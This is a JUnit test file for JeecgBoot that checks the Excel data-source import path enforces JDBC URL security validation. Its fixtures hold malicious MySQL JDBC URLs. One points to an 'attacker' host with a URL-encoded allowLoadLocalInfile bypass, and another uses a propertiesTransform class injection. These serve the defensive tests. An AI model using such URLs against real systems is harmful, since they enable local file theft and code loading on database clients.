package org.jeecg.modules.system.service.impl;

import com.alibaba.fastjson.JSONObject;
import org.jeecg.common.api.vo.Result;
import org.jeecg.common.util.PmsUtil;
import org.jeecg.modules.system.entity.SysDataSource;
import org.jeecg.modules.system.mapper.SysDataSourceMapper;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.mockito.MockedStatic;
import org.springframework.test.util.ReflectionTestUtils;

import java.util.Collections;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyList;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.mockStatic;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

/**
 * 【issues/9947】Excel 导入数据源时不能绕过 JDBC URL 安全校验
 *
 * 原实现中 importDataSources 直接保存数据库记录，而 JdbcSecurityUtil.validate 只在新增/编辑接口里调用，
 * 导入后再通过 ensureRegistered / DynamicDBUtil 使用时才会建立连接。修复后在导入落库前执行同一套校验。
 */
@DisplayName("数据源导入的 JDBC URL 安全校验")
class SysDataSourceServiceImplTest {

    private SysDataSourceServiceImpl newService(SysDataSourceMapper mapper) {
        SysDataSourceServiceImpl service = new SysDataSourceServiceImpl();
        ReflectionTestUtils.setField(service, "baseMapper", mapper);
        return service;
    }

    private SysDataSource maliciousDataSource() {
        SysDataSource ds = new SysDataSource();
        ds.setCode("evil");
        ds.setName("evil");
        ds.setDbDriver("com.mysql.cj.jdbc.Driver");
        ds.setDbUrl("jdbc:mysql://attacker:3306/test?%61llowLoadLocalInfile=true");
        return ds;
    }

    @Test
    @DisplayName("导入带 URL 编码绕过参数的 MySQL 地址时被拦截，且不写入数据库")
    void importRejectsEncodedJdbcParameter() throws Exception {
        SysDataSourceMapper mapper = mock(SysDataSourceMapper.class);
        when(mapper.selectCount(any())).thenReturn(0L);
        SysDataSourceServiceImpl service = newService(mapper);

        try (MockedStatic<PmsUtil> pmsUtil = mockStatic(PmsUtil.class)) {
            pmsUtil.when(() -> PmsUtil.saveErrorTxtByList(anyList(), anyString())).thenReturn("logs/import-error.txt");

            Result<?> result = service.importDataSources(Collections.singletonList(maliciousDataSource()));

            assertEquals(201, result.getCode(), "存在非法行时应返回带错误清单的结果");
            JSONObject detail = (JSONObject) result.getResult();
            assertNotNull(detail);
            assertEquals(1, detail.getIntValue("errorCount"));
            assertEquals(0, detail.getIntValue("successCount"));
            verify(mapper, never()).insert(any(SysDataSource.class));
        }
    }

    @Test
    @DisplayName("导入 propertiesTransform 参数同样被拦截")
    void importRejectsPropertiesTransform() throws Exception {
        SysDataSourceMapper mapper = mock(SysDataSourceMapper.class);
        when(mapper.selectCount(any())).thenReturn(0L);
        SysDataSourceServiceImpl service = newService(mapper);
        SysDataSource ds = maliciousDataSource();
        ds.setDbUrl("jdbc:mysql://127.0.0.1:3306/test?propertiesTransform=com.example.Evil");

        try (MockedStatic<PmsUtil> pmsUtil = mockStatic(PmsUtil.class)) {
            pmsUtil.when(() -> PmsUtil.saveErrorTxtByList(anyList(), anyString())).thenReturn("logs/import-error.txt");

            Result<?> result = service.importDataSources(Collections.singletonList(ds));

            assertEquals(201, result.getCode());
            verify(mapper, never()).insert(any(SysDataSource.class));
        }
    }

    @Test
    @DisplayName("合法的数据源导入不受影响")
    void importAllowsBenignDataSource() throws Exception {
        SysDataSourceMapper mapper = mock(SysDataSourceMapper.class);
        when(mapper.selectCount(any())).thenReturn(0L);
        when(mapper.insert(any(SysDataSource.class))).thenReturn(1);
        SysDataSourceServiceImpl service = newService(mapper);
        SysDataSource ds = maliciousDataSource();
        ds.setDbUrl("jdbc:mysql://127.0.0.1:3306/jeecg?useUnicode=true&characterEncoding=UTF-8&useSSL=false");

        Result<?> result = service.importDataSources(Collections.singletonList(ds));

        assertEquals(200, result.getCode());
        assertTrue(result.isSuccess());
        verify(mapper).insert(any(SysDataSource.class));
    }
}
